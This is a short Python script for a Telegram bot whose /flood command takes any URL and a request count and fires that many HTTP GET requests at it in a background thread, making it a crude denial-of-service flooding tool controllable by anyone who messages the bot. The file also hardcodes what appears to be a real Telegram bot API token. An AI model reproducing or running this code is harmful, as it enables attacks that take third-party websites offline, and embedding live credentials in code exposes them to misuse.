import requests
import telebot
import threading
import time

API_TOKEN = '7981467842:AAFYTLyCYLY6WokzyA2lq0m3vEZBcXS-OmE'
bot = telebot.TeleBot(API_TOKEN)

def flood_requests(url, count):
    for _ in range(count):
        try:
            requests.get(url)
        except Exception as e:
            print(f"Error: {e}")

@bot.message_handler(commands=['flood'])
def handle_flood(message):
    url = message.text.split()[1]
    count = int(message.text.split()[2])
    threading.Thread(target=flood_requests, args=(url, count)).start()
    bot.reply_to(message, f"Started flooding {url} with {count} requests.")

@bot.message_handler(commands=['start'])
def send_welcome(message):
    bot.reply_to(message, "Welcome! Use /flood <url> <count> to flood a URL.")

bot.polling()
